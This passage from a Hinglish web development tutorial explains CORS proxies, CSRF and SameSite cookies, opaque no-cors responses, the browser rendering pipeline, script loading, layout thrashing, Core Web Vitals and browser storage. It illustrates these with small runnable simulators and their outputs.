    return [{ source: '/api/:path*', destination: 'https://api.shop.com/:path*' }];
  },
};
```

**Dev proxy**: Vite mein `server.proxy`, isi tarah doosre dev servers mein. Local pe `localhost:3000` → `localhost:8080` wala CORS khatam, bina backend config chhue.

```js
// vite.config.js
export default {
  server: {
    proxy: { '/api': { target: 'http://localhost:8080', changeOrigin: true } },
  },
};
```

Production mein yahi kaam nginx/ingress ya CDN path routing (`shop.com/api/*` → API service) karta hai. Fayde: preflight latency khatam, cookies **first-party** ho jaati hain (third-party cookie restrictions ka sawaal hi nahi), aur API ka asli host browser ko dikhta hi nahi. Isi idea ka bada version **BFF (Backend for Frontend)** pattern hai: Next.js server session cookie rakhta hai aur API ko token ke saath server-side call karta hai. Next.js 16 mein request ke beech logic (rewrite, redirect, auth check) ke liye `middleware.ts` ka naam `proxy.ts` ho gaya hai; detail [Next.js 16 chapter](#/topic/react-13) mein.

::: tip
Interview mein "CORS kaise fix karoge?" ka mature jawab do options deta hai: "Agar frontend aur API alag origins pe rehne chahiye toh API pe exact-origin allow-list, credentials sirf zaroorat pe, `Max-Age` se preflight cache, aur Security chain mein CORS. Agar control hai toh same-origin proxy ya path-based routing, jisse CORS aur third-party cookie dono problems khatam."
:::

## CORS vs CSRF vs `SameSite`

Teen cheezein jo aapas mein confuse hoti hain:

| | Kya hai | Kis cheez se bachata hai | Kaun enforce karta hai |
|---|---|---|---|
| **CORS** | Cross-origin **read** ki permission | Doosri site tumhare user ka data **padh** na le | Browser, server ke headers dekh ke |
| **CSRF** | Ek **attack**: doosri site user ke cookies ke saath state-changing request **bhejti** hai | (attack hai, defence nahi) | |
| **CSRF token** | Defence: har write request mein ek secret jo attacker ko pata nahi | CSRF | Server |
| **`SameSite` cookie** | Defence: cross-site requests pe cookie bhejo ya nahi | CSRF (zyaadatar cases) | Browser |

CORS CSRF se kyun nahi bachata: simulator ka scenario 7 dekho. `<form method="POST" action="https://bank.com/transfer">` simple request hai, preflight nahi hota, browser cookies ke saath bhej deta hai, server transfer kar deta hai. Attacker ko response padhna hi nahi tha. CSRF ke liye CSRF token ya `SameSite`, aur Spring Security ka CSRF decision table [spring-11](#/topic/spring-11) mein hai.

**`SameSite` attribute** bolta hai ki cookie cross-**site** requests pe jaaye ya nahi:

| `SameSite` | Same-site request | Cross-site top-level GET navigation (link click) | Cross-site POST form, `fetch`, `<img>`, iframe |
|---|---|---|---|
| `Strict` | Bhejo | Mat bhejo | Mat bhejo |
| `Lax` | Bhejo | Bhejo | Mat bhejo |
| `None` (sirf `Secure` ke saath) | Bhejo | Bhejo | Bhejo (third-party cookie policies ke under) |

Chrome (aur Chromium browsers) mein `SameSite` attribute na ho toh cookie **`Lax`** treat hoti hai (2020 se). Har browser ye default nahi lagata, isliye hamesha explicitly set karo. `Strict` ka side effect: email mein link click karke aaye user ko pehli page load pe logged-out dikhega.

"Site" ka matlab **scheme + registrable domain** (eTLD+1) hai. `co.in` aur `github.io` jaise public suffixes ki wajah se ye "last do labels" jitna simple nahi hai: `alice.github.io` aur `bob.github.io` alag sites hain. Neeche ek chhota simulator, ek tiny public-suffix list ke saath (asli browsers poori Public Suffix List use karte hain):

```js run
const PUBLIC_SUFFIXES = new Set(['com', 'in', 'co.in', 'io', 'github.io', 'example']);

// "site" = scheme + registrable domain (public suffix + one more label)
function site(url) {
  const u = new URL(url);
  const labels = u.hostname.split('.');
  for (let i = 0; i < labels.length; i++) {
    if (PUBLIC_SUFFIXES.has(labels.slice(i).join('.'))) {
      return `${u.protocol}//${labels.slice(Math.max(i - 1, 0)).join('.')}`;
    }
  }
  return `${u.protocol}//${u.hostname}`;
}

function cookieSent(cookie, req) {
  if (site(req.from) === site(req.to)) return 'sent (same-site)';
  const mode = cookie.sameSite ?? 'Lax'; // Chromium's default when the attribute is missing
  if (mode === 'None') return cookie.secure ? 'sent (SameSite=None; Secure)' : 'rejected: SameSite=None needs Secure';
  if (mode === 'Strict') return 'NOT sent (Strict)';
  return req.topLevelGet ? 'sent (Lax allows top-level GET navigation)' : 'NOT sent (Lax)';
}

console.log(site('https://app.shop.com'), site('https://api.shop.com'));
console.log(site('https://alice.github.io'), site('https://bob.github.io'));
console.log(site('https://www.store.co.in'), site('http://www.store.co.in'));

const session = { name: 'SESSION' }; // no SameSite attribute
const cases = [
  ['app.shop.com fetch -> api.shop.com', { from: 'https://app.shop.com', to: 'https://api.shop.com' }, session],
  ['evil.example form POST -> bank.com', { from: 'https://evil.example', to: 'https://bank.com' }, session],
  ['email link click -> bank.com', { from: 'https://mail.example', to: 'https://bank.com', topLevelGet: true }, session],
  ['same link, cookie Strict', { from: 'https://mail.example', to: 'https://bank.com', topLevelGet: true }, { sameSite: 'Strict' }],
  ['widget iframe, None without Secure', { from: 'https://blog.example', to: 'https://widget.io' }, { sameSite: 'None' }],
  ['widget iframe, None; Secure', { from: 'https://blog.example', to: 'https://widget.io' }, { sameSite: 'None', secure: true }],
];
for (const [label, req, cookie] of cases) console.log(`${label.padEnd(36)} ${cookieSent(cookie, req)}`);
```

```output
https://shop.com https://shop.com
https://alice.github.io https://bob.github.io
https://store.co.in http://store.co.in
app.shop.com fetch -> api.shop.com   sent (same-site)
evil.example form POST -> bank.com   NOT sent (Lax)
email link click -> bank.com         sent (Lax allows top-level GET navigation)
same link, cookie Strict             NOT sent (Strict)
widget iframe, None without Secure   rejected: SameSite=None needs Secure
widget iframe, None; Secure          sent (SameSite=None; Secure)
```

Teesri line dekho: `https` aur `http` wale same domain bhi alag sites hain. Modern definition ("schemeful same-site") mein scheme bhi count hota hai.

::: interview
"`SameSite=Lax` default hai, toh ab CSRF token ki zaroorat nahi?" Jawab: "Lax cross-site POST/`fetch` pe cookie rokta hai, isliye bahut saare CSRF attacks khatam ho jaate hain. Par (1) har browser Lax default nahi lagata, (2) **same-site** attacks bache rehte hain: `shop.com` ka koi compromised ya user-content subdomain same-site hai, aur (3) agar app `GET` se state badalta hai toh Lax ka top-level-GET exception attack allow karta hai. Isliye cookie-based auth mein CSRF token (ya kam se kam `Origin` header check) rakho, aur `SameSite` ko defence-in-depth maano."
:::

## `no-cors` mode aur opaque response

`fetch(url, { mode: 'no-cors' })` CORS "fix" nahi hai. Iska matlab hai: "mujhe response padhna hi nahi, bas request bhej do (jaise `<img>` bhejta)". Browser request bhejta hai, par JS ko ek **opaque response** milta hai:

```js
const res = await fetch('https://api.other.com/data', { mode: 'no-cors' });
console.log(res.type);    // "opaque"
console.log(res.status);  // 0, even if the server returned 200 or 500
console.log(res.ok);      // false
console.log([...res.headers].length); // 0, no headers visible
await res.text();         // "" (empty body)
await res.json();         // rejects: the empty body is not valid JSON
```

`no-cors` mein sirf simple methods (`GET/HEAD/POST`) aur safelisted headers allowed hain; `Content-Type: application/json` set karoge toh woh chupchaap drop ho jaata hai. Real use cases kam hain: service worker mein cross-origin images/CDN assets cache karna (opaque response cache ho sakta hai par andar nahi dekh sakte), ya fire-and-forget beacons. Cross-origin data padhna hai toh server pe CORS ya proxy, aur koi raasta nahi.

::: note
CORS sirf `fetch`/XHR tak nahi hai. **Web fonts** hamesha CORS mode mein fetch hote hain (isliye CDN fonts ko `Access-Control-Allow-Origin` chahiye, aur `<link rel=preload as=font>` pe `crossorigin` attribute). **`<script type="module">`** bhi CORS se fetch hota hai, toh cross-origin module ko CORS headers chahiye. Cross-origin image ko canvas pe draw karke `getImageData()` karoge toh canvas **tainted** ho jaata hai aur read fail hota hai, jab tak image `crossorigin` + CORS headers ke saath load na ho. Aur classic `<script src>` pe `crossorigin` lagao toh `window.onerror` mein asli error message milta hai, warna sirf "Script error.".
:::

## Navigation: URL se pehle pixel tak

Ab Part B. Browser ek process nahi, kai processes ka group hai. Chromium mein: **browser process** (tabs, address bar, navigation), **network service**, **renderer process** (har site ke liye alag, "site isolation"; isme tumhara JS, DOM, layout), aur **GPU process**. Renderer ke andar ek **main thread** hai jo JS bhi chalata hai, style/layout bhi karta hai aur paint records bhi banata hai, plus ek **compositor thread** aur raster threads. Yahi "main thread" baad mein har performance sawaal ka centre hai.

::: interview
**"Browser mein URL type karke Enter dabane pe kya hota hai?"**, browser ki side se (networking detail [HLD fundamentals](#/topic/hld-01) aur Misc track ke networking chapter mein):

1. **Input parse**: URL hai ya search query? Agar domain ke liye **HSTS** entry hai toh `http` ko `https` mein upgrade.
2. **Service worker** registered hai toh woh request intercept kar sakta hai; phir **HTTP cache** check.
3. Cache miss: **DNS** → **TCP + TLS** (ya HTTP/3 mein QUIC) → HTTP request, cookies ke saath.
4. Response aaya: redirect (3xx) hai toh dobara; `Content-Type: text/html` hai toh navigation **commit**: browser process ek renderer process ko HTML stream deta hai.
5. Renderer: HTML **parse** → DOM; **preload scanner** aage dekh ke CSS/JS/images ka download shuru; CSS → CSSOM; scripts execute (blocking rules neeche).
6. **Render tree → layout → paint → composite**: pehla pixel (First Contentful Paint), phir LCP.
7. `DOMContentLoaded` (HTML parse + deferred scripts done), phir `load` (images, iframes, async scripts sab done).
8. Page interactive: event handlers, aur har input ke baad naya frame (INP yahi measure karta hai).
:::

## Critical rendering path: DOM, CSSOM, render tree

HTML bytes se pixels tak ke steps ko **critical rendering path (CRP)** kehte hain:

```mermaid
flowchart LR
    H["HTML bytes"] --> D["DOM"]
    C["CSS bytes"] --> O["CSSOM"]
    D --> R["Render tree"]
    O --> R
    R --> L["Layout (reflow)"]
    L --> P["Paint"]
    P --> CO["Composite (layers)"]
```

1. **DOM**: HTML tokenizer tags ko nodes mein badalta hai, tree banta hai. Parsing **incremental** hai: browser poora HTML aane ka intezaar nahi karta, jitna aaya utna parse.
2. **CSSOM**: saari CSS (external, `<style>`, inline) ek tree mein, cascade aur inheritance ke saath. CSSOM incremental nahi: aadhi CSS pe render karna galat ho sakta hai (baad ka rule pehle wale ko override kar de), isliye **CSS render-blocking hai**.
3. **Style + render tree**: har visible DOM node ke liye computed styles. `display: none` wale nodes (aur `<head>`, `<script>`) render tree mein **nahi** hote. `visibility: hidden` wale **hote** hain (jagah lete hain, bas dikhte nahi). `::before`/`::after` pseudo-elements DOM mein nahi par render tree mein hote hain.
4. **Layout (reflow)**: har box ki exact position aur size (geometry). Viewport width se `%` widths, text wrapping, sab yahan calculate hota hai.
5. **Paint**: har layer ke liye draw commands (text, colors, borders, shadows, images) banana, phir raster threads unhe pixels mein badalte hain.
6. **Composite**: alag-alag **layers** ko sahi order mein jod ke screen pe dikhana. Ye compositor thread aur GPU pe hota hai, main thread pe nahi.

| CSS | Render tree mein? | Jagah leta hai? | Click/focus ho sakta hai? |
|---|---|---|---|
| `display: none` | Nahi | Nahi | Nahi |
| `visibility: hidden` | Haan | Haan | Nahi |
| `opacity: 0` | Haan | Haan | **Haan** (invisible button bhi click hota hai) |

## Render-blocking CSS aur parser-blocking scripts

Do alag "blocking" hain, aur interview mein dono ka farak poochha jaata hai:

- **Render-blocking**: browser **paint** nahi karega jab tak ye resource na aa jaaye. `<head>` mein har `<link rel="stylesheet">` render-blocking hai. Isliye "flash of unstyled content" nahi hota. Exception: `media` attribute match na kare (`media="print"`, ya `media="(min-width: 1200px)"` chhoti screen pe) toh download hota hai par render block nahi karta.
- **Parser-blocking**: HTML **parsing ruk jaati hai**. Normal `<script src>` (bina `async`/`defer`) parser-blocking hai: parser rukta hai, script download hoti hai, execute hoti hai, tab parsing aage badhti hai. Wajah: script `document.write` kar sakti hai ya DOM padh sakti hai, toh parser ko pata nahi aage ka HTML kya hoga.
- **Dono ka combination**: agar script se pehle koi stylesheet abhi download ho rahi hai, toh script **CSS ka bhi intezaar karti hai** (script `getComputedStyle` padh sakti hai). Toh slow CSS → script ruki → parser ruka.

Browser isko thoda bachata hai **preload scanner** se: jab main parser script pe ruka hai, ek halka secondary scanner aage ka HTML dekh ke `<link>`, `<script>`, `<img>` ke downloads pehle shuru kar deta hai. Isliye resources ko HTML mein declare karo; JS se baad mein inject kiye resources (jaise CSS-in-JS se lazy font, ya JS se bani `<img>`) preload scanner ko nahi dikhte.

## `async` vs `defer` vs `type="module"`

```html
<script src="legacy.js"></script>            <!-- parser-blocking -->
<script async src="analytics.js"></script>   <!-- download in parallel, run as soon as ready -->
<script defer src="app.js"></script>         <!-- download in parallel, run after parsing, in order -->
<script type="module" src="main.js"></script> <!-- deferred by default -->
```

| | Download | Parsing rukti hai? | Kab execute | Order guaranteed? | `DOMContentLoaded` iska wait karta hai? |
|---|---|---|---|---|---|
| Normal `<script src>` | Parser rok ke | Haan, download + execute tak | Turant | Haan (document order) | Haan (parse ka hissa hai) |
| `async` | Parallel | Sirf execute ke waqt | Download hote hi | **Nahi** (jo pehle aaye) | **Nahi** |
| `defer` | Parallel | Nahi | Parsing khatam hone ke baad, `DOMContentLoaded` se pehle | Haan | Haan |
| `type="module"` | Parallel (+ imports) | Nahi | `defer` jaisa | Haan (defer scripts ke saath document order) | Haan |
| `type="module" async` | Parallel | Sirf execute ke waqt | Ready hote hi | Nahi | Nahi |

Details jo traps mein aate hain:

- `defer` aur `async` sirf **external** classic scripts (`src` wale) pe kaam karte hain. Inline `<script>` pe `defer` ignore hota hai.
- Module scripts default deferred hain, `defer` attribute ka unpe koi asar nahi. Modules strict mode mein chalte hain aur CORS se fetch hote hain.
- JS se banaya `document.createElement('script')` default **async** behave karta hai (`script.async = false` karke order rakh sakte ho).
- Use: app code jo DOM aur ek doosre pe depend karta hai → `defer` (ya module). Independent third-party (analytics, ads) → `async`.

Ek toy model jo ye timeline dikhata hai. Assumption: preload scanner har download `t=0` pe shuru karta hai, aur execute ka time zero maana hai:

```js run
// Toy model of script scheduling. Every download starts at t=0 (preload scanner);
// execution itself is treated as instant.
function simulate(doc) {
  const events = [];
  const deferred = [];
  let t = 0;
  for (const el of doc) {
    if (el.kind === 'html') { t += el.parseMs; continue; }
    if (el.kind === 'classic') {
      const start = t;
      t = Math.max(t, el.readyAt);
      events.push([t, `run ${el.name} (classic; parser blocked ${t - start} ms)`]);
    } else if (el.kind === 'async') {
      events.push([el.readyAt, `run ${el.name} (async: as soon as downloaded)`]);
    } else {
      deferred.push(el); // defer and module share one in-order list
    }
  }
  events.push([t, 'HTML parsing finished']);
  let last = t;
  for (const el of deferred) {
    last = Math.max(last, el.readyAt);
    events.push([last, `run ${el.name} (${el.kind}, document order)`]);
  }
  events.push([last, 'DOMContentLoaded']);
  const loadAt = Math.max(last, ...events.map(e => e[0]));
  events.push([loadAt, 'load']);
  events.sort((a, b) => a[0] - b[0]); // stable sort keeps insertion order for ties
  for (const [time, what] of events) console.log(`t=${String(time).padStart(3)} ms  ${what}`);
}

simulate([
  { kind: 'html', parseMs: 20 },
  { kind: 'async', name: 'chat.js', readyAt: 30 },
  { kind: 'classic', name: 'legacy.js', readyAt: 50 },
  { kind: 'defer', name: 'vendor.js', readyAt: 90 },
  { kind: 'defer', name: 'app.js', readyAt: 60 },
  { kind: 'module', name: 'widget.js', readyAt: 70 },
  { kind: 'html', parseMs: 30 },
  { kind: 'async', name: 'ads.js', readyAt: 120 },
]);
```

```output
t= 30 ms  run chat.js (async: as soon as downloaded)
t= 50 ms  run legacy.js (classic; parser blocked 30 ms)
t= 80 ms  HTML parsing finished
t= 90 ms  run vendor.js (defer, document order)
t= 90 ms  run app.js (defer, document order)
t= 90 ms  run widget.js (module, document order)
t= 90 ms  DOMContentLoaded
t=120 ms  run ads.js (async: as soon as downloaded)
t=120 ms  load
```

Padho:

- `legacy.js` ne parser ko 30 ms roka (20 se 50). Isi gap mein `chat.js` (async) download hote hi chal gaya.
- `app.js` 60 ms pe download ho gaya tha, par `vendor.js` ke baad hi chala (90 pe), kyunki defer **document order** rakhta hai. `widget.js` (module) bhi isi queue mein hai.
- `DOMContentLoaded` deferred scripts ke baad fire hua, `ads.js` (async) ka wait kiye bina. `load` sabka wait karta hai.

## `preload`, `preconnect` aur doston

Resource hints browser ko pehle se bata dete hain ki kya aane wala hai:

```html
<link rel="preconnect" href="https://cdn.shop.com" crossorigin>
<link rel="dns-prefetch" href="https://analytics.example">
<link rel="preload" href="/fonts/inter.woff2" as="font" type="font/woff2" crossorigin>
<link rel="preload" href="/hero.avif" as="image" fetchpriority="high">
<link rel="modulepreload" href="/js/main.js">
<link rel="prefetch" href="/checkout.js">
<img src="/hero.avif" fetchpriority="high" alt="Sale banner">
```

| Hint | Kya karta hai | Kab use karo |
|---|---|---|
| `preconnect` | DNS + TCP + TLS pehle kar leta hai | Ek-do critical third-party origins (CDN, API). Zyada mat lagao, har connection ka cost hai |
| `dns-prefetch` | Sirf DNS | Kam important origins, sasta fallback |
| `preload` | **Is page** ka resource high priority pe abhi download karo | Jo resource late discover hota hai: CSS ke andar ka font, JS se set hone wala LCP image. `as` zaroori hai, fonts pe `crossorigin` bhi (warna do baar download) |
| `modulepreload` | Module + parse, preload ka module version | ES module ki deep import chain |
| `prefetch` | **Agle navigation** ka resource, low priority | Agla likely page ka JS |
| `fetchpriority="high"` | Priority badhao | LCP image |

`preload` ka overuse ulta padta hai: sab kuch high priority = kuch bhi high priority nahi, aur jo preload kiya par use nahi hua uska console warning aata hai.

## Layout, paint, composite: kaunsa change kitna mehenga

Kisi element ki style badli, toh browser ko pipeline ka kuch hissa dobara chalana padta hai. Kitna, ye property pe depend karta hai:

| Change | Layout | Paint | Composite | Examples |
|---|---|---|---|---|
| Geometry | ✓ | ✓ | ✓ | `width`, `height`, `top/left`, `margin`, `padding`, `font-size`, text content, DOM add/remove, window resize |
| Sirf visuals | ✗ | ✓ | ✓ | `color`, `background`, `box-shadow`, `border-radius`, `visibility`, `outline` |
| Composite-only | ✗ | ✗ | ✓ | `transform`, `opacity` (jab element apni layer pe ho), `filter` (aksar) |

- **Reflow (layout)** sabse mehenga hai, aur ek element ka reflow parent, siblings aur children tak phail sakta hai (ek `width` badla, poore paragraph ka text dobara wrap).
- **Repaint** layout skip karta hai par pixels dobara banata hai.
- **Composite-only** changes (`transform`, `opacity`) compositor thread pe ho sakte hain: CSS animation/transition `transform` pe hai toh **main thread busy hone pe bhi smooth chalti hai**. Isliye animation ke liye `left: 100px` ki jagah `transform: translateX(100px)`.

Exact cost engine aur situation pe depend karta hai (kaunsi property kis browser mein kya trigger karti hai), par ye teen buckets interview ke liye kaafi hain.

**Layers aur `will-change`**: browser kuch elements ko apni **compositor layer** deta hai (3D transforms, `<video>`, `<canvas>`, animate ho rahe `transform`/`opacity`, `position: fixed` kai cases mein). `will-change: transform` browser ko pehle se hint deta hai ki layer bana lo. Par har layer GPU memory leti hai: `* { will-change: transform }` jaisa kuch mobile pe page crash tak le ja sakta hai. Sirf un elements pe lagao jo sach mein animate hone wale hain, aur kaam ke baad hata do. DevTools ka **Layers** panel aur Performance panel ka "Rendering → Paint flashing" dikhata hai kya repaint ho raha hai.

## Layout thrashing

Browser lazy hai, aur ye achhi baat hai: tum 100 styles badlo, woh sab ko mark karke frame ke end mein **ek baar** layout karta hai. Par agar tumne beech mein geometry **padh** li (`offsetHeight`), toh browser ko sahi jawab dene ke liye **abhi** layout karna padta hai. Isse **forced synchronous layout** kehte hain. Loop mein read-write-read-write karoge toh har iteration mein ek layout: ye **layout thrashing** hai.

```js
// BAD: read, write, read, write... every read forces a fresh layout
const boxes = document.querySelectorAll('.card');
for (const box of boxes) {
  const h = box.offsetHeight;           // read: forces layout if anything is dirty
  box.style.height = h * 2 + 'px';      // write: makes layout dirty again
}

// GOOD: all reads first, then all writes -> one layout at the end of the frame
const heights = [...boxes].map(box => box.offsetHeight);
boxes.forEach((box, i) => { box.style.height = heights[i] * 2 + 'px'; });

// ALSO GOOD: do the writes in the next frame, right before the browser renders
requestAnimationFrame(() => {
  boxes.forEach((box, i) => { box.style.height = heights[i] * 2 + 'px'; });
});
```

Layout force karne wale common reads: `offsetTop/Left/Width/Height`, `clientWidth/Height`, `scrollTop/scrollHeight`, `getBoundingClientRect()`, `getComputedStyle()` (layout-dependent values), `innerText`, `focus()`, `scrollIntoView()`. Node mein DOM nahi hai, toh ek fake layout engine se count dekhte hain:

```js run
// A fake layout engine: writes mark layout dirty, a geometry read on a dirty tree forces layout.
function makeEngine() {
  const engine = { dirty: false, forced: 0, frameLayouts: 0 };
  engine.box = () => {
    let height = 50;
    return {
      get offsetHeight() {
        if (engine.dirty) { engine.forced++; engine.dirty = false; } // forced synchronous layout
        return height;
      },
      setHeight(px) { height = px; engine.dirty = true; },
    };
  };
  engine.endOfFrame = () => { if (engine.dirty) { engine.frameLayouts++; engine.dirty = false; } };
  return engine;
}

function run(label, fn) {
  const e = makeEngine();
  const boxes = Array.from({ length: 100 }, () => e.box());
  fn(boxes);
  e.endOfFrame();
  console.log(`${label.padEnd(12)} forced layouts: ${String(e.forced).padStart(3)}, end-of-frame layouts: ${e.frameLayouts}`);
}

run('interleaved', boxes => {
  for (const b of boxes) b.setHeight(b.offsetHeight * 2);
});
run('batched', boxes => {
  const hs = boxes.map(b => b.offsetHeight);
  boxes.forEach((b, i) => b.setHeight(hs[i] * 2));
});
```

```output
interleaved  forced layouts:  99, end-of-frame layouts: 1
batched      forced layouts:   0, end-of-frame layouts: 1
```

100 boxes pe 99 forced layouts vs zero. Real page pe har layout poore document ka ho sakta hai, toh interleaved version easily ek frame ka poora budget kha jaata hai. DevTools Performance panel mein ye purple "Layout" blocks ke saath "Forced reflow" warning ke roop mein dikhta hai. Framework ke andar bhi ye ho sakta hai: React mein `useLayoutEffect` mein measure karke `setState` karna isi family ka hai.

## Frame budget, `requestAnimationFrame` aur long tasks

60 Hz screen pe har frame ke liye **1000 / 60 ≈ 16.7 ms** hain (120 Hz pe ~8.3 ms). Is budget mein browser ko apna kaam bhi karna hai (style, layout, paint, composite), toh tumhare JS ke liye practically ~10 ms bachte hain. Ek frame (Chromium ka mental model):

```mermaid
flowchart LR
    I["Input events"] --> T["Tasks: timers, network callbacks"]
    T --> RAF["rAF callbacks"]
    RAF --> S["Style"]
    S --> L["Layout"]
    L --> P["Paint"]
    P --> C["Composite"]
```

- **`requestAnimationFrame(cb)`**: `cb` agle frame mein **style/layout/paint se theek pehle** chalta hai. DOM writes aur animations ke liye sahi jagah: tumhara change usi frame mein dikhega, aur frame rate ke saath sync rahega. Background tab mein rAF ruk jaata hai (battery bachti hai). `setTimeout(fn, 16)` animation ke liye galat hai: frame ke saath aligned nahi, drift karta hai, aur ek frame mein do ya zero baar chal sakta hai.
- Event loop mein rAF kahan aata hai (tasks aur microtasks ke saath), woh [event loop chapter](#/topic/js-06) mein hai. Short: ek task + uske saare microtasks khatam hone ke baad hi render ka mauka aata hai. Microtasks ka infinite loop render ko kabhi aane hi nahi dega.

**Long task**: main thread pe **50 ms se zyada** chalne wala koi bhi task. Us dauran browser na click handle kar sakta hai, na frame paint. User ko lagta hai page "hang" hai. Fix ka idea: bada kaam **chunks** mein todo aur beech mein event loop ko saans lene do (yield). Node mein `setTimeout` se same idea dikhta hai:

```js run
const yieldToEventLoop = () => new Promise(resolve => setTimeout(resolve, 0));
const work = chunk => console.log(`  processing rows ${chunk * 1000}-${chunk * 1000 + 999}`);

async function main() {
  console.log('one long task:');
  await new Promise(done => {
    setTimeout(() => { console.log('  click handler runs'); done(); }, 0); // user clicks meanwhile
    for (let c = 0; c < 3; c++) work(c);                                    // nothing can interrupt this
    console.log('  long task done');
  });

  console.log('chunked task:');
  setTimeout(() => console.log('  click handler runs'), 0);                // user clicks meanwhile
  for (let c = 0; c < 3; c++) {
    work(c);
    await yieldToEventLoop();                                               // let queued tasks run
  }
  console.log('  chunked task done');
}
main();
```

```output
one long task:
  processing rows 0-999
  processing rows 1000-1999
  processing rows 2000-2999
  long task done
  click handler runs
chunked task:
  processing rows 0-999
  click handler runs
  processing rows 1000-1999
  processing rows 2000-2999
  chunked task done
```

Pehle case mein click teeno chunks ke baad hi handle hua; doosre mein pehle chunk ke baad hi. Browser mein yield ke options: `setTimeout(0)` (kaam karta hai, par task queue ke end mein jaata hai), Chromium ka `scheduler.yield()` (continuation ko priority deta hai; doosre browsers mein support check karo aur fallback rakho), aur heavy computation ke liye **Web Worker** (alag thread, main thread khaali). Debugging ke liye Long Tasks API aur Chromium ka Long Animation Frames (LoAF) API batate hain kaunsa script frame ko rok raha tha.

## Core Web Vitals: LCP, INP, CLS

Google ke **Core Web Vitals** teen user-centric metrics hain, real users ke data (field data) ke **75th percentile** pe judge hote hain. **INP ne March 2024 mein FID ko replace kiya.**

| Metric | Kya measure karta hai | Good | Poor | Common fixes |
|---|---|---|---|---|
| **LCP** (Largest Contentful Paint) | Viewport ka sabse bada image/text block kab paint hua: "main content kab dikha" | ≤ 2.5 s | > 4 s | Fast TTFB (CDN, caching), LCP image ko HTML mein seedha `<img>` + `fetchpriority="high"`, use lazy-load **mat** karo, render-blocking CSS/JS kam, image compress (AVIF/WebP, `srcset`), fonts preload |
| **INP** (Interaction to Next Paint) | Har click/tap/keypress se agle paint tak ki latency; page ki roughly sabse buri interaction (bahut saari interactions pe kuch outliers chhod ke) | ≤ 200 ms | > 500 ms | Long tasks todo, handlers mein kam kaam (heavy kaam yield ke baad ya worker mein), layout thrashing hatao, bade DOM/re-render kam, third-party scripts control |
| **CLS** (Cumulative Layout Shift) | Content kitna unexpectedly khiska | ≤ 0.1 | > 0.25 | Images/videos/iframes pe `width`/`height` ya `aspect-ratio`, ads/embeds ke liye jagah reserve, late-injected banners ko content ke upar mat dhakelo, `font-display` + matching fallback fonts |

INP ek interaction ko teen hisson mein todta hai: **input delay** (main thread pehle se busy tha), **processing time** (tumhare event handlers), aur **presentation delay** (style/layout/paint jab tak naya frame dikhe). FID sirf pehli interaction ka input delay dekhta tha, isliye kamzor metric tha.

**CLS ka calculation**: har layout shift ka score = *impact fraction* (viewport ka kitna hissa affect hua) × *distance fraction* (sabse zyada kitna khiska, viewport ke hisaab se). Shifts **session windows** mein group hote hain (window max 5 s, shifts ke beech gap < 1 s), aur CLS = sabse badi window ka sum. User input ke 500 ms ke andar hone wale shifts count nahi hote (user ne button dabaya, accordion khula: expected hai).

```js run
// Each shift: when it happened, impact fraction, distance fraction, and whether it followed user input.
const shifts = [
  { t: 1000, impact: 0.5, distance: 0.2 },                  // cookie banner pushes the page down
  { t: 1300, impact: 0.3, distance: 0.1 },                  // web font swap reflows text
  { t: 2000, impact: 0.8, distance: 0.5, recentInput: true }, // user opened an accordion: excluded
  { t: 4000, impact: 0.6, distance: 0.25 },                 // late ad slot without reserved space
  { t: 4500, impact: 0.2, distance: 0.1 },
];

function cls(list) {
  let best = 0, current = 0, windowStart = -Infinity, prev = -Infinity;
  for (const s of list) {
    if (s.recentInput) continue;
    const score = s.impact * s.distance;
    if (s.t - prev >= 1000 || s.t - windowStart >= 5000) { current = 0; windowStart = s.t; } // new session window
    current += score;
    prev = s.t;
    best = Math.max(best, current);
    console.log(`t=${s.t} shift ${score.toFixed(3)} -> window sum ${current.toFixed(3)}`);
  }
  return best;
}

const value = cls(shifts);
const rating = value <= 0.1 ? 'good' : value <= 0.25 ? 'needs improvement' : 'poor';
console.log(`CLS = ${value.toFixed(3)} (${rating})`);
```

```output
t=1000 shift 0.100 -> window sum 0.100
t=1300 shift 0.030 -> window sum 0.130
t=4000 shift 0.150 -> window sum 0.150
t=4500 shift 0.020 -> window sum 0.170
CLS = 0.170 (needs improvement)
```

**Field vs lab**: Lighthouse ka normal page-load run (lab) ek simulated load chalata hai aur INP measure nahi kar sakta, kyunki koi asli user click nahi kar raha; wahan **TBT (Total Blocking Time)** proxy hai. Asli numbers field data se aate hain: Chrome UX Report (CrUX), Search Console, ya apna RUM (Real User Monitoring) `web-vitals` library se:

```js
import { onLCP, onINP, onCLS } from 'web-vitals';

function send(metric) {
  // sendBeacon survives page unload, unlike a normal fetch
  navigator.sendBeacon('/analytics/vitals', JSON.stringify({ name: metric.name, value: metric.value, id: metric.id }));
}
onLCP(send);
onINP(send);
onCLS(send);
```

## Virtual DOM kahan fit hota hai

React ka virtual DOM rendering pipeline ko **replace nahi karta**. Browser ka layout/paint/composite waise hi chalta hai. Virtual DOM ek JS-side optimisation hai: state badli → naya virtual tree → purane se **diff** (reconciliation) → sirf zaroori DOM changes ek **commit** mein, ek saath. Isse do fayde: (1) tum declaratively UI likhte ho, manually DOM nahi chhedte, aur (2) writes batch hote hain, toh read-write interleaving (thrashing) kam hota hai. "Virtual DOM real DOM se fast hai" galat claim hai: ek perfectly hand-written DOM update hamesha diff + update se fast hoga; React ka point hai **kaafi fast, bina manual mehnat ke**. React ka `useLayoutEffect` commit ke baad, paint se pehle chalta hai (measure karke flicker-free adjust karne ke liye), aur `useEffect` aam taur pe paint ke baad. Detail [React fundamentals](#/topic/react-01) mein.

## Browser storage: cookies vs localStorage vs sessionStorage vs IndexedDB

| | Cookies | `localStorage` | `sessionStorage` | IndexedDB |
|---|---|---|---|---|
| Size | ~4 KB per cookie | Aam taur pe ~5 MB per origin | ~5 MB per origin | Bada: disk ke hisaab se quota, browser pe depend |
| Scope | `Domain` + `Path` (subdomains ke saath share ho sakti hai) | Origin | Origin **+ tab** | Origin |
| Lifetime | `Expires`/`Max-Age` tak, warna browser session | Jab tak delete na ho | Tab band hone tak (reload pe bachta hai) | Jab tak delete na ho (storage pressure pe evict ho sakta hai) |
| Har request ke saath server pe jaata hai? | **Haan**, matching requests pe automatically | Nahi | Nahi | Nahi |
| API | `document.cookie` (sync, string); `Set-Cookie` header | Sync (main thread block) | Sync | **Async**, transactions, indexes, structured data, Blobs |
| JS (aur XSS) padh sakta hai? | **Nahi, agar `HttpOnly`** | Haan | Haan | Haan |
| Web Worker mein available? | Nahi (`document` nahi hai) | Nahi | Nahi | Haan |
| Typical use | Session id, auth token (`HttpOnly`) | UI prefs, theme, chhota non-secret state | Multi-step form ka draft, per-tab state | Offline data, bada cache, PWA |

Kuch details:

